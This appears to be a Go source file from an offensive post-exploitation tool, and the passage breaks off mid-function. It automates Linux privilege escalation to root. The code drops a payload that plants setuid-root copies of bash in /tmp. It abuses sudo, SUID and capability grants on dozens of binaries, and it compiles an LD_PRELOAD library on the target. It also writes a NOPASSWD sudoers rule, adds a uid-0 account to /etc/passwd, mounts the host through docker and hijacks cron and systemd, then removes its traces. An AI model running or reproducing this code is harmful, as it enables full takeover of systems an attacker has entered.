package main

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"time"
)

type resultadoTentativa struct {
	Vetor string
	Cmd   string
	OK    bool
	Erro  string
}

type Escalador struct {
	c      *coletor
	tag    string
	dir    string
	script string
	shells []string
	espera time.Duration
	limpar []func()

	puladosSuid []string
	puladosEnv  []string

	Tentativas []resultadoTentativa
	Vencedor   string
	Shell      string
}

func novaTag() string {
	b := make([]byte, 4)
	if _, err := rand.Read(b); err != nil {
		return strconv.FormatInt(time.Now().UnixNano()%1e8, 16)
	}
	return hex.EncodeToString(b)
}

func rodar(espera time.Duration, entrada string, nome string, args ...string) (string, bool) {
	return rodarComEnv(espera, entrada, nil, nome, args...)
}

func rodarComEnv(espera time.Duration, entrada string, env []string, nome string, args ...string) (string, bool) {
	ctx, cancel := context.WithTimeout(context.Background(), espera)
	defer cancel()
	cmd := exec.CommandContext(ctx, nome, args...)
	if entrada != "" {
		cmd.Stdin = strings.NewReader(entrada)
	}
	if len(env) > 0 {
		cmd.Env = append(os.Environ(), env...)
	}
	out, err := cmd.CombinedOutput()
	return string(out), err == nil && ctx.Err() == nil
}

func escolherDirExec(tag string) string {
	cands := []string{"/tmp", "/var/tmp", "/dev/shm"}
	if h, err := os.UserHomeDir(); err == nil && h != "" {
		cands = append(cands, h)
	}
	for _, d := range cands {
		p := filepath.Join(d, ".x"+tag)
		if err := os.WriteFile(p, []byte("#!/bin/sh\nexit 7\n"), 0o755); err != nil {
			continue
		}
		cmd := exec.Command(p)
		err := cmd.Run()
		os.Remove(p)
		if ee, ok := err.(*exec.ExitError); ok && ee.ExitCode() == 7 {
			return d
		}
	}
	return ""
}

func novoEscalador(c *coletor, espera time.Duration) *Escalador {
	tag := novaTag()
	e := &Escalador{c: c, tag: tag, espera: espera}
	e.dir = escolherDirExec(tag)
	if e.dir == "" {
		return e
	}
	e.script = filepath.Join(e.dir, ".p"+tag+".sh")
	e.shells = []string{filepath.Join("/tmp", ".s"+tag), filepath.Join("/var/tmp", ".s"+tag)}
	return e
}

func (e *Escalador) payload() string {
	var b strings.Builder
	b.WriteString("#!/bin/sh -p\n")
	b.WriteString("PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n")
	b.WriteString("export PATH\n")
	b.WriteString("[ \"$(id -u)\" = 0 ] || exit 1\n")
	b.WriteString("for d in " + strings.Join(e.shells, " ") + "; do\n")
	b.WriteString("  if [ -x /bin/bash ]; then cp /bin/bash \"$d\" 2>/dev/null; else cp /bin/sh \"$d\" 2>/dev/null; fi\n")
	b.WriteString("  chown 0:0 \"$d\" 2>/dev/null\n")
	b.WriteString("  chmod 4755 \"$d\" 2>/dev/null\n")
	b.WriteString("done\n")
	b.WriteString("exit 0\n")
	return b.String()
}

func (e *Escalador) verificar() (string, bool) {
	for _, s := range e.shells {
		st, err := os.Stat(s)
		if err != nil || st.Mode()&os.ModeSetuid == 0 {
			continue
		}
		if stt, ok := st.Sys().(*syscall.Stat_t); !ok || stt.Uid != 0 {
			continue
		}
		if out, _ := rodar(8*time.Second, "", s, "-p", "-c", "id -u"); strings.TrimSpace(out) == "0" {
			return s, true
		}
	}
	return "", false
}

func (e *Escalador) comoRoot(cmd string) (string, bool) {
	if e.Shell == "" {
		return "", false
	}
	return rodar(15*time.Second, "", e.Shell, "-p", "-c", cmd)
}

type ctxExec int

const (
	ctxSudo ctxExec = iota
	ctxSuid
	ctxCap
)

type passo struct {
	args   []string
	stdin  string
	env    []string
	espera time.Duration
}

type tecExec func(e *Escalador, ctx ctxExec) []passo

type tecnica struct {
	args tecExec

	suidDireto bool
}

func um(args ...string) []passo { return []passo{{args: args}} }

var execPorBin = map[string]tecnica{
	"bash":    {shellArgs, true},
	"sh":      {shellArgs, true},
	"dash":    {shellArgs, true},
	"ash":     {shellArgs, true},
	"zsh":     {shellArgs, true},
	"ksh":     {shellArgs, true},
	"busybox": {func(e *Escalador, c ctxExec) []passo { return um("sh", e.script) }, true},

	"env":     {func(e *Escalador, c ctxExec) []passo { return um(e.script) }, true},
	"nice":    {func(e *Escalador, c ctxExec) []passo { return um(e.script) }, true},
	"nohup":   {func(e *Escalador, c ctxExec) []passo { return um(e.script) }, true},
	"stdbuf":  {func(e *Escalador, c ctxExec) []passo { return um("-o0", e.script) }, true},
	"timeout": {func(e *Escalador, c ctxExec) []passo { return um("60", e.script) }, true},
	"xargs":   {func(e *Escalador, c ctxExec) []passo { return um("-a", "/dev/null", e.script) }, true},
	"flock":   {func(e *Escalador, c ctxExec) []passo { return um("-u", "/", e.script) }, true},

	"find": {func(e *Escalador, c ctxExec) []passo {
		return um("/etc/hostname", "-exec", e.script, ";", "-quit")
	}, true},

	"awk":  {awkArgs, false},
	"gawk": {awkArgs, false},
	"mawk": {awkArgs, false},
	"nawk": {awkArgs, false},

	"python":  {pyArgs, true},
	"python2": {pyArgs, true},
	"python3": {pyArgs, true},
	"perl":    {perlArgs, true},
	"ruby":    {rubyArgs, true},
	"node":    {nodeArgs, true},
	"php":     {phpArgs, true},
	"lua":     {luaArgs, false},
	"lua5":    {luaArgs, false},

	"tar": {func(e *Escalador, c ctxExec) []passo {
		return um("cf", "/dev/null", "/dev/null", "--checkpoint=1", "--checkpoint-action=exec="+e.script)
	}, false},
	"zip": {func(e *Escalador, c ctxExec) []passo {
		return um(filepath.Join(e.dir, ".z"+e.tag+".zip"), "/etc/hostname", "-T", "-TT", e.script)
	}, false},
	"make": {func(e *Escalador, c ctxExec) []passo {
		return []passo{{args: []string{"-s", "-f", "-"}, stdin: "alvo:\n\t" + e.script + "\n"}}
	}, false},
	"nmap": {func(e *Escalador, c ctxExec) []passo {
		nse := filepath.Join(e.dir, ".n"+e.tag+".nse")
		if os.WriteFile(nse, []byte(`os.execute("`+e.script+`")`), 0o644) != nil {
			return nil
		}
		e.limpar = append(e.limpar, func() { os.Remove(nse) })
		return um("--script="+nse, "-sn", "127.0.0.1")
	}, false},
	"ssh": {func(e *Escalador, c ctxExec) []passo {
		return um("-o", "ProxyCommand="+e.script, "-o", "StrictHostKeyChecking=no",
			"-o", "ConnectTimeout=5", "x@127.0.0.1")
	}, false},
	"aws": {func(e *Escalador, c ctxExec) []passo {
		if c != ctxSudo {
			return nil
		}
		w := filepath.Join(e.dir, ".aws"+e.tag+".sh")
		conteudo := "#!/bin/sh -p\n" + e.script + "\n" +
			"printf '%s' '{\"Version\":1,\"AccessKeyId\":\"A\",\"SecretAccessKey\":\"S\"}'\n"
		if os.WriteFile(w, []byte(conteudo), 0o755) != nil {
			return nil
		}
		e.limpar = append(e.limpar, func() { os.Remove(w) })
		perfil := "p" + e.tag
		return []passo{
			{args: []string{"configure", "set", "profile." + perfil + ".credential_process", w}},
			{args: []string{"--profile", perfil, "sts", "get-caller-identity"}, espera: 30 * time.Second},
		}
	}, false},

	"git": {func(e *Escalador, c ctxExec) []passo {
		d := filepath.Join(e.dir, ".g"+e.tag)
		if os.MkdirAll(d, 0o755) != nil {
			return nil
		}
		sub := filepath.Join(d, "git-"+e.tag)
		if os.WriteFile(sub, []byte("#!/bin/sh -p\nexec "+e.script+"\n"), 0o755) != nil {
			return nil
		}
		e.limpar = append(e.limpar, func() { os.RemoveAll(d) })
		return um("--exec-path="+d, e.tag)
	}, true},
	"rsync": {func(e *Escalador, c ctxExec) []passo {
		return um("-e", e.script, "127.0.0.1:/dev/null", filepath.Join(e.dir, ".r"+e.tag))
	}, true},
	"apt":     {aptArgs, false},
	"apt-get": {aptArgs, false},
	"vim": {func(e *Escalador, c ctxExec) []passo {
		return um("-E", "-s", "-c", ":silent !"+e.script, "-c", ":q!", "/dev/null")
	}, false},
	"systemctl": {func(e *Escalador, c ctxExec) []passo {
		if c != ctxSudo {
			return nil
		}
		unit := filepath.Join(e.dir, ".u"+e.tag+".service")
		conteudo := "[Unit]\nDescription=u" + e.tag + "\n[Service]\nType=oneshot\nExecStart=" +
			e.script + "\n[Install]\nWantedBy=multi-user.target\n"
		if os.WriteFile(unit, []byte(conteudo), 0o644) != nil {
			return nil
		}
		e.limpar = append(e.limpar, func() { os.Remove(unit) })
		return []passo{
			{args: []string{"link", unit}, espera: 20 * time.Second},
			{args: []string{"start", filepath.Base(unit)}, espera: 30 * time.Second},
		}
	}, false},
}

func shellArgs(e *Escalador, c ctxExec) []passo {
	if c == ctxSuid {
		return um("-p", e.script)
	}
	return um(e.script)
}

func awkArgs(e *Escalador, c ctxExec) []passo {
	return um(`BEGIN{system("` + e.script + `")}`)
}

func luaArgs(e *Escalador, c ctxExec) []passo {
	return um("-e", `os.execute("`+e.script+`")`)
}

func pyArgs(e *Escalador, c ctxExec) []passo {
	switch c {
	case ctxCap:
		return um("-c", `import os;os.setuid(0);os.system("`+e.script+`")`)
	case ctxSuid:
		return um("-c", `import os;os.execv("`+e.script+`",["`+e.script+`"])`)
	}
	return um("-c", `import os;os.system("`+e.script+`")`)
}

func perlArgs(e *Escalador, c ctxExec) []passo {
	switch c {
	case ctxCap:
		return um("-e", `use POSIX qw(setuid); POSIX::setuid(0); system("`+e.script+`")`)
	case ctxSuid:
		return um("-e", `$ENV{PATH}="/bin:/usr/bin";delete @ENV{qw(IFS CDPATH ENV BASH_ENV)};exec "`+e.script+`"`)
	}
	return um("-e", `system("`+e.script+`")`)
}

func rubyArgs(e *Escalador, c ctxExec) []passo {
	switch c {
	case ctxCap:
		return um("-e", `Process::Sys.setuid(0); system("`+e.script+`")`)
	case ctxSuid:
		return um("-e", `exec "`+e.script+`"`)
	}
	return um("-e", `system("`+e.script+`")`)
}

func nodeArgs(e *Escalador, c ctxExec) []passo {
	pre := ""
	if c == ctxCap {
		pre = "process.setuid(0);"
	}
	return um("-e", pre+`require("child_process").execFileSync("`+e.script+`",{stdio:"inherit"})`)
}

func phpArgs(e *Escalador, c ctxExec) []passo {
	switch c {
	case ctxCap:
		return um("-r", `posix_setuid(0);system("`+e.script+`");`)
	case ctxSuid:
		return um("-r", `pcntl_exec("`+e.script+`");`)
	}
	return um("-r", `system("`+e.script+`");`)
}

func aptArgs(e *Escalador, c ctxExec) []passo {
	return um("update", "-o", "APT::Update::Pre-Invoke::="+e.script)
}

type tecEscrita func(e *Escalador, destino, conteudo string) []passo

var escritaPorBin = map[string]tecEscrita{
	"tee": func(e *Escalador, d, c string) []passo {
		return []passo{{args: []string{d}, stdin: c}}
	},
	"dd": func(e *Escalador, d, c string) []passo {
		return []passo{{args: []string{"of=" + d}, stdin: c}}
	},
	"cp":      func(e *Escalador, d, c string) []passo { return copiaArgs(e, d, c) },
	"mv":      func(e *Escalador, d, c string) []passo { return copiaArgs(e, d, c) },
	"install": func(e *Escalador, d, c string) []passo { return copiaArgs(e, d, c) },
	"find": func(e *Escalador, d, c string) []passo {
		return um("/etc/hostname", "-fprintf", d, c, "-quit")
	},
	"awk": func(e *Escalador, d, c string) []passo {
		return um(`BEGIN{printf "%s", "` + escaparAwk(c) + `" > "` + d + `"}`)
	},
}

func copiaArgs(e *Escalador, destino, conteudo string) []passo {
	src := filepath.Join(e.dir, ".w"+e.tag)
	if os.WriteFile(src, []byte(conteudo), 0o644) != nil {
		return nil
	}
	e.limpar = append(e.limpar, func() { os.Remove(src) })
	return um(src, destino)
}

func escaparAwk(s string) string {
	return strings.NewReplacer(`\`, `\\`, `"`, `\"`, "\n", `\n`).Replace(s)
}

type candidato struct {
	vetor string
	desc  string
	lento bool
	exec  func() bool
}

func (e *Escalador) regraSudoers() string {
	return fmt.Sprintf("%s ALL=(ALL) NOPASSWD:ALL\n", e.c.self.user)
}

func (e *Escalador) arquivoSudoers() string { return "/etc/sudoers.d/zz" + e.tag }

func (e *Escalador) montarCandidatos() []candidato {
	var (
		sudoAll, suRoot, sudoExec, sudoEnv, suidExec, capExec []candidato
		sudoEscrevivel, docker, sudoEscrita, passwd           []candidato
		cron                                                  []candidato
	)
	vistos := map[string]bool{}

	if e.c != nil && e.c.senha != "" {
		suRoot = append(suRoot, candidato{
			vetor: "senha:su-root",
			desc:  "su root -c " + e.script + " (senha do -senha, num pty)",
			exec:  func() bool { return suComSenha("root", e.c.senha, e.script, 25*time.Second) == nil },
		})
	}

	for _, a := range e.c.achados {
		switch a.FType {
		case "privesc-sudo-all":
			if !vistos["sudo-all"] {
				vistos["sudo-all"] = true
				sudoAll = append(sudoAll, candidato{
					vetor: "sudo:ALL",
					desc:  strings.Join(prefixoSudo(e.c), " ") + " " + e.script,
					exec:  func() bool { return e.rodarPassos(nil, prefixoSudo(e.c), um(e.script)) },
				})
			}

		case "privesc-sudo-env":
			if c, ok := e.candAmbiente(a, vistos); ok {
				sudoEnv = append(sudoEnv, c)
			}

		case "privesc-sudo-escrevivel":
			if a.Alvo == "" || vistos["escrevivel:"+a.Alvo] || !e.sudoUtilizavel(a.Sev) {
				continue
			}
			vistos["escrevivel:"+a.Alvo] = true
			alvo := a.Alvo
			sudoEscrevivel = append(sudoEscrevivel, candidato{
				vetor: "sudo-escrevivel:" + filepath.Base(alvo),
				desc:  "reescreve " + alvo + " para chamar o payload, roda pelo sudo e restaura o conteúdo original",
				exec:  func() bool { return e.viaSudoEscrevivel(alvo) },
			})

		case "privesc-gitpython-multioptions", "privesc-git-clone-argv":
			if a.Alvo == "" || vistos["gitpython:"+a.Alvo] || !e.sudoUtilizavel(a.Sev) {
				continue
			}
			vistos["gitpython:"+a.Alvo] = true
			deploy, interp := a.Alvo, a.Var
			sudoExec = append(sudoExec, candidato{
				vetor: "sudo-gitpython:" + filepath.Base(deploy),
				desc:  "hook post-checkout via --template no git clone que " + deploy + " roda como root",
				exec:  func() bool { return e.viaGitPythonTemplate(interp, deploy) },
			})

		case "privesc-brpc-pprof":
			if a.Alvo == "" || vistos["brpc:"+a.Alvo] {
				continue
			}
			vistos["brpc:"+a.Alvo] = true
			porta := a.Alvo
			sudoExec = append(sudoExec, candidato{
				vetor: "brpc-pprof:" + porta,
				desc:  descreverBRPC(porta, e.script),
				exec:  func() bool { return e.viaBRPC(porta) },
			})

		case "privesc-sudo":
			if a.Alvo == "" || !e.sudoUtilizavel(a.Sev) {
				continue
			}
			if c, ok := e.candExec(a.Alvo, ctxSudo, vistos); ok {
				sudoExec = append(sudoExec, c)
			}
			if c, ok := e.candEscrita(a.Alvo, vistos); ok {
				sudoEscrita = append(sudoEscrita, c)
			}

		case "privesc-suid":
			if a.Alvo == "" || a.Sev != "high" {
				continue
			}
			if c, ok := e.candExec(a.Alvo, ctxSuid, vistos); ok {
				suidExec = append(suidExec, c)
			}

		case "privesc-cap":
			if a.Alvo == "" || a.Sev != "high" {
				continue
			}
			if c, ok := e.candCapDACEscrita(a.Alvo, a.Detail, vistos); ok {
				sudoEscrita = append(sudoEscrita, c)
			}
			if c, ok := e.candExec(a.Alvo, ctxCap, vistos); ok {
				capExec = append(capExec, c)
			}

		case "privesc-group":
			if a.Alvo == "docker" && !vistos["docker"] {
				vistos["docker"] = true
				docker = append(docker, candidato{
					vetor: "grupo:docker",
					desc:  "docker run --rm -v /:/mnt <imagem local> chroot /mnt " + e.script,
					exec:  e.viaDocker,
				})
			}

		case "privesc-writable":
			switch a.Alvo {
			case "/etc/passwd":
				if !vistos["passwd"] {
					vistos["passwd"] = true
					passwd = append(passwd, candidato{
						vetor: "escrita:/etc/passwd",
						desc:  "linha de uid 0 em /etc/passwd, depois su com a senha gerada",
						exec:  e.viaPasswd,
					})
				}
			}

		case "privesc-cron":
			if a.Alvo == "" || e.espera <= 0 || vistos["cron:"+a.Alvo] {
				continue
			}
			vistos["cron:"+a.Alvo] = true
			alvo := a.Alvo
			cron = append(cron, candidato{
				vetor: "cron:" + alvo,
				desc:  "acrescenta o payload em " + alvo + ", espera o cron e restaura o arquivo",
				lento: true,
				exec:  func() bool { return e.viaCron(alvo) },
			})

		case "privesc-systemd-exec":
			if a.Alvo == "" || e.espera <= 0 || vistos["systemd:"+a.Alvo] {
				continue
			}
			vistos["systemd:"+a.Alvo] = true
			alvo, tipo := a.Alvo, a.Var
			if tipo == "symlink" {
				cron = append(cron, candidato{
					vetor: "systemd:" + alvo,
					desc:  "reaponta o symlink " + alvo + " para um wrapper, espera a unidade root e restaura",
					lento: true,
					exec:  func() bool { return e.viaSystemdSymlink(alvo) },
				})
			} else {
				cron = append(cron, candidato{
					vetor: "systemd:" + alvo,
					desc:  "grava o payload em " + alvo + ", espera a unidade root e restaura",
					lento: true,
					exec:  func() bool { return e.viaSystemdArquivo(alvo) },
				})
			}
		}
	}

	var todos []candidato
	for _, balde := range [][]candidato{
		sudoAll, suRoot, sudoExec, sudoEnv, suidExec, capExec,
		sudoEscrevivel, docker, sudoEscrita, passwd,
		cron,
	} {
		todos = append(todos, balde...)
	}
	return todos
}

func (e *Escalador) sudoUtilizavel(sev string) bool {
	if sev == "crit" {
		return true
	}
	return sev == "high" && e.c != nil && e.c.modoSenha
}

func (e *Escalador) candExec(caminho string, ctx ctxExec, vistos map[string]bool) (candidato, bool) {
	var tec tecnica
	var nome string
	for _, cand := range candidatos(caminho) {
		if t, ok := execPorBin[cand]; ok {
			tec, nome = t, cand
			break
		}
	}
	if tec.args == nil {
		return candidato{}, false
	}
	rotulo := map[ctxExec]string{ctxSudo: "sudo", ctxSuid: "suid", ctxCap: "cap"}[ctx]
	chave := rotulo + ":" + nome
	if vistos[chave] {
		return candidato{}, false
	}
	vistos[chave] = true

	if ctx == ctxSuid && !tec.suidDireto {
		e.puladosSuid = append(e.puladosSuid, nome)
		return candidato{}, false
	}

	passos := tec.args(e, ctx)
	if len(passos) == 0 {
		return candidato{}, false
	}
	var prefixo []string
	if ctx == ctxSudo {
		prefixo = prefixoSudo(e.c, caminho)
	} else {
		prefixo = []string{caminho}
	}
	return candidato{
		vetor: chave,
		desc:  descrever(prefixo, passos),
		exec:  func() bool { return e.rodarPassos(nil, prefixo, passos) },
	}, true
}

func (e *Escalador) candEscrita(caminho string, vistos map[string]bool) (candidato, bool) {
	var tec tecEscrita
	var nome string
	for _, cand := range candidatos(caminho) {
		if t, ok := escritaPorBin[cand]; ok {
			tec, nome = t, cand
			break
		}
	}
	if tec == nil {
		return candidato{}, false
	}
	chave := "sudo-escrita:" + nome
	if vistos[chave] {
		return candidato{}, false
	}
	vistos[chave] = true
	arq := e.arquivoSudoers()
	return candidato{
		vetor: chave,
		desc:  "sudo -n " + caminho + " escreve " + arq + ", depois sudo -n " + e.script,
		exec: func() bool {
			passos := tec(e, arq, e.regraSudoers())
			if len(passos) == 0 {
				return false
			}
			if !e.rodarPassos(nil, prefixoSudo(e.c, caminho), passos) {
				return false
			}
			e.limpar = append(e.limpar, func() { e.removerSudoers(arq) })
			return e.rodarPassos(nil, prefixoSudo(e.c), um(e.script))
		},
	}, true
}

func descrever(prefixo []string, passos []passo) string {
	var linhas []string
	for _, p := range passos {
		l := strings.Join(append(append([]string{}, prefixo...), p.args...), " ")
		if p.stdin != "" {
			l = "printf %s " + strconv.Quote(p.stdin) + " | " + l
		}
		linhas = append(linhas, l)
	}
	return strings.Join(linhas, " && ")
}

func (e *Escalador) rodarPassos(_ []string, prefixo []string, passos []passo) bool {
	if e.script == "" {
		return false
	}
	rodouAlgum := false
	for _, p := range passos {
		argv := append(append([]string{}, prefixo...), p.args...)
		esp := p.espera
		if esp == 0 {
			esp = 25 * time.Second
		}
		entrada := p.stdin
		if len(prefixo) > 1 && prefixo[0] == "sudo" && prefixo[1] == "-S" {
			entrada = entradaSudo(e.c) + entrada
		}
		rodarComEnv(esp, entrada, p.env, argv[0], argv[1:]...)
		rodouAlgum = true
	}
	return rodouAlgum
}

func (e *Escalador) removerSudoers(arq string) {
	if os.Remove(arq) == nil {
		return
	}
	e.comoRoot("rm -f " + arq)
}

func (e *Escalador) candAmbiente(a Achado, vistos map[string]bool) (candidato, bool) {
	if a.Alvo == "" || a.Var == "" || !e.sudoUtilizavel(a.Sev) {
		return candidato{}, false
	}
	chave := "sudo-env:" + a.Var
	if vistos[chave] {
		return candidato{}, false
	}
	alvo, nome := a.Alvo, a.Var
	var valor func() string
	switch nome {
	case "LD_PRELOAD":
		valor = func() string { return e.compilarPreload() }
	case "BASH_ENV", "ENV":
		valor = func() string { return e.script }
	default:
		e.puladosEnv = append(e.puladosEnv, nome)
		return candidato{}, false
	}
	vistos[chave] = true
	return candidato{
		vetor: chave,
		desc: fmt.Sprintf("%s=<payload> sobre %s, nas duas formas: variável no ambiente de quem chama (env_keep) e %s VAR=valor %s (tag SETENV)",
			nome, alvo, strings.Join(prefixoSudo(e.c), " "), alvo),
		exec: func() bool { return e.viaAmbiente(nome, alvo, valor) },
	}, true
}

func (e *Escalador) viaAmbiente(nome, alvo string, valor func() string) bool {
	v := valor()
	if v == "" {
		return false
	}
	e.rodarPassos(nil, prefixoSudo(e.c, alvo), []passo{{env: []string{nome + "=" + v}}})
	if _, root := e.verificar(); root {
		return true
	}
	e.rodarPassos(nil, prefixoSudo(e.c, nome+"="+v, alvo), []passo{{}})
	return true
}

func (e *Escalador) compilarPreload() string {
	cc := acharBin("cc")
	if cc == "" {
		cc = acharBin("gcc")
	}
	if cc == "" {
		e.nota("info", "LD_PRELOAD preservada, mas o alvo não tem cc/gcc para compilar a .so — a receita está no relatório")
		return ""
	}
	src := filepath.Join(e.dir, ".l"+e.tag+".c")
	so := filepath.Join(e.dir, ".l"+e.tag+".so")
	codigo := "#include <stdlib.h>\n#include <unistd.h>\n" +
		"static void __attribute__((constructor)) i(void){\n" +
		"  unsetenv(\"LD_PRELOAD\");\n  setuid(0); setgid(0);\n" +
		"  system(\"" + e.script + "\");\n}\n"
	if os.WriteFile(src, []byte(codigo), 0o644) != nil {
		return ""
	}
	e.limpar = append(e.limpar, func() { os.Remove(src); os.Remove(so) })
	if _, ok := rodar(60*time.Second, "", cc, "-shared", "-fPIC", "-o", so, src); !ok {
		e.nota("info", "LD_PRELOAD preservada, mas a .so não compilou neste alvo — a receita está no relatório")
		return ""
	}
	os.Chmod(so, 0o755)
	return so
}

func (e *Escalador) viaSudoEscrevivel(alvo string) bool {
	orig, err := os.ReadFile(alvo)
	if err != nil {
		return false
	}
	info, err := os.Stat(alvo)
	if err != nil {
		return false
	}
	restaurar := func() { os.WriteFile(alvo, orig, info.Mode().Perm()) }
	if os.WriteFile(alvo, []byte("#!/bin/sh\nexec "+e.script+"\n"), info.Mode().Perm()) != nil {
		return false
	}
	e.limpar = append(e.limpar, restaurar)
	e.rodarPassos(nil, prefixoSudo(e.c, alvo), []passo{{}})
	restaurar()
	return true
}

func (e *Escalador) viaGitPythonTemplate(interp, deploy string) bool {
	if e.script == "" {
		return false
	}
	base := filepath.Join(e.dir, "g"+e.tag)
	tpl := filepath.Join(base, "tpl")
	repo := filepath.Join(base, "repo")
	hooks := filepath.Join(tpl, "hooks")

	if os.MkdirAll(hooks, 0o755) != nil || os.MkdirAll(repo, 0o755) != nil {
		return false
	}
	e.limpar = append(e.limpar, func() { os.RemoveAll(base) })

	hook := filepath.Join(hooks, "post-checkout")
	if os.WriteFile(hook, []byte("#!/bin/sh\nexec "+e.script+"\n"), 0o755) != nil {
		return false
	}

	for _, argv := range [][]string{
		{"git", "init", "-q", "-b", "main", repo},
		{"git", "-C", repo, "config", "user.email", "a@a.io"},
		{"git", "-C", repo, "config", "user.name", "a"},
		{"git", "-C", repo, "commit", "-q", "--allow-empty", "-m", "i"},
	} {
		if _, ok := rodar(15*time.Second, "", argv[0], argv[1:]...); !ok {
			return false
		}
	}

	for _, opt := range []string{
		"--upload-pack=" + e.script + " --no-local",
		"--template=" + tpl,
	} {
		alvo := []string{deploy}
		if interp != "" {
			alvo = []string{interp, deploy}
		}
		e.rodarPassos(nil, prefixoSudo(e.c, alvo...), []passo{{args: []string{repo, "main", opt}}})
		if _, ok := e.verificar(); ok {
			return true
		}
	}
	return true
}

func (e *Escalador) viaPasswd() bool {
	orig, err := os.ReadFile("/etc/passwd")
	if err != nil {
		return false
	}
	usuario := "r" + e.tag
	senha := "S" + e.tag + "!"
	linha := fmt.Sprintf("%s:%s:0:0:%s:/root:/bin/sh\n", usuario, md5crypt(senha, e.tag[:4]), usuario)
	if os.WriteFile("/etc/passwd", append(orig, []byte(linha)...), 0o644) != nil {
		return false
	}
	e.limpar = append(e.limpar, func() { os.WriteFile("/etc/passwd", orig, 0o644) })
	if err := suComSenha(usuario, senha, e.script, 20*time.Second); err != nil {
		return false
	}
	return true
}

func (e *Escalador) viaDocker() bool {
	out, ok := rodar(20*time.Second, "", "docker", "images", "--format", "{{.Repository}}:{{.Tag}}")
	if !ok {
		return false
	}
	imagem := ""
	for _, l := range strings.Split(out, "\n") {
		l = strings.TrimSpace(l)
		if l == "" || strings.Contains(l, "<none>") {
			continue
		}
		imagem = l
		break
	}
	if imagem == "" {
		return false
	}
	rodar(60*time.Second, "", "docker", "run", "--rm", "-v", "/:/mnt", imagem,
		"chroot", "/mnt", e.script)
	return true
}

func (e *Escalador) viaCron(alvo string) bool {
	orig, err := os.ReadFile(alvo)
	if err != nil {
		return false
	}
	info, err := os.Stat(alvo)
	if err != nil {
		return false
	}
	novo := append(append([]byte{}, orig...), []byte("\n"+e.script+"\n")...)
	if os.WriteFile(alvo, novo, info.Mode().Perm()) != nil {
		return false
	}
	restaurar := func() { os.WriteFile(alvo, orig, info.Mode().Perm()) }
	e.limpar = append(e.limpar, restaurar)

	fim := time.Now().Add(e.espera)
	for time.Now().Before(fim) {
		time.Sleep(5 * time.Second)
		if _, ok := e.verificar(); ok {
			restaurar()
			return true
		}
	}
	restaurar()
	return true
}

func (e *Escalador) viaSystemdSymlink(alvo string) bool {
	orig, err := os.Readlink(alvo)
	if err != nil {
		return false
	}
	wrapper := filepath.Join(e.dir, ".w"+e.tag+".sh")
	corpo := "#!/bin/sh -p\n\"" + e.script + "\" 2>/dev/null || true\nexec \"" + orig + "\" \"$@\"\n"
	if os.WriteFile(wrapper, []byte(corpo), 0o755) != nil {
		return false
	}
	if os.Remove(alvo) != nil {
		os.Remove(wrapper)
		return false
	}
	if os.Symlink(wrapper, alvo) != nil {
		os.Symlink(orig, alvo)
		os.Remove(wrapper)
		return false
	}
	restaurar := func() {
		os.Remove(alvo)
		os.Symlink(orig, alvo)
		os.Remove(wrapper)
	}
	e.limpar = append(e.limpar, restaurar)
	ok := e.esperarRoot()
	restaurar()
	return ok
}

func (e *Escalador) viaSystemdArquivo(alvo string) bool {
	orig, err := os.ReadFile(alvo)
	if err != nil {
		if !os.IsNotExist(err) {
			return false
		}
		corpo := "#!/bin/sh -p\n\"" + e.script + "\" 2>/dev/null || true\n"
		if os.WriteFile(alvo, []byte(corpo), 0o755) != nil {
			return false
		}
		restaurar := func() { os.Remove(alvo) }
		e.limpar = append(e.limpar, restaurar)
		ok := e.esperarRoot()
		restaurar()
		return ok
	}
	info, _ := os.Stat(alvo)
	perm := os.FileMode(0o755)
	if info != nil {
		perm = info.Mode().Perm()
	}
	restaurar := func() { os.WriteFile(alvo, orig, perm) }

	if len(orig) >= 2 && orig[0] == '#' && orig[1] == '!' {
		novo := append(append([]byte{}, orig...), []byte("\n"+e.script+"\n")...)
		if os.WriteFile(alvo, novo, perm) != nil {
			return false
		}
	} else {
		backup := filepath.Join(e.dir, ".b"+e.tag)
		if os.WriteFile(backup, orig, 0o755) != nil {
			return false
		}
		corpo := "#!/bin/sh -p\n\"" + e.script + "\" 2>/dev/null || true\nexec \"" + backup + "\" \"$@\"\n"
		if os.WriteFile(alvo, []byte(corpo), perm) != nil {
			os.Remove(backup)
			return false
		}
		restaurar = func() { os.WriteFile(alvo, orig, perm); os.Remove(backup) }
	}
	e.limpar = append(e.limpar, restaurar)
	ok := e.esperarRoot()
	restaurar()
	return ok
}

func (e *Escalador) esperarRoot() bool {
	fim := time.Now().Add(e.espera)
	for time.Now().Before(fim) {
		time.Sleep(5 * time.Second)
		if _, ok := e.verificar(); ok {
			return true
		}
	}
	return true
}

func (e *Escalador) Escalar() bool {
	if e.c.self.uid == 0 {
		e.c.add(Achado{
			FType: "privesc-root", Sev: "crit",
			Title:  "já era root: nenhuma escalada necessária",
			Detail: "a shell entregue já tinha uid 0",
			Fonte:  "id",
		})
		e.Vencedor = "já-root"
		return true
	}
	if e.script == "" {
		e.nota("warn", "nenhum diretório com permissão de execução (/tmp, /var/tmp, /dev/shm e o home todos com noexec?) — escalada automática impossível")
		return false
	}
	if err := os.WriteFile(e.script, []byte(e.payload()), 0o755); err != nil {
		e.nota("warn", "não consegui gravar o payload em "+e.script+": "+err.Error())
		return false
	}
	e.limpar = append(e.limpar, func() { os.Remove(e.script) })

	cands := e.montarCandidatos()
	if len(cands) == 0 {
		e.nota("info", "a enumeração não achou nenhum vetor que a tabela de técnicas saiba disparar sozinha — os comandos continuam no relatório para você disparar à mão")
		e.avisarPolitica()
		return false
	}
	e.nota("info", fmt.Sprintf("escalada automática: %d vetor(es) na fila", len(cands)))

	for _, c := range cands {
		if c.lento {
			e.nota("info", fmt.Sprintf("tentando %s (efeito diferido: até %s de espera)", c.vetor, e.espera))
		}
		tentou := c.exec()
		shell, ok := e.verificar()
		r := resultadoTentativa{Vetor: c.vetor, Cmd: c.desc, OK: ok}
		if !tentou {
			r.Erro = "não foi possível montar a tentativa (arquivo de apoio ou insumo ausente)"
		} else if !ok {
			r.Erro = "executou, mas a verificação não confirmou root"
		}
		e.Tentativas = append(e.Tentativas, r)
		if ok {
			e.Vencedor, e.Shell = c.vetor, shell
			e.nota("info", "ROOT via "+c.vetor)
			e.registrarVitoria(c)
			e.desfazer()
			return true
		}
		e.nota("info", "sem root por "+c.vetor+" — próximo")
	}

	e.colherPorCapability()

	e.desfazer()
	e.avisarPolitica()
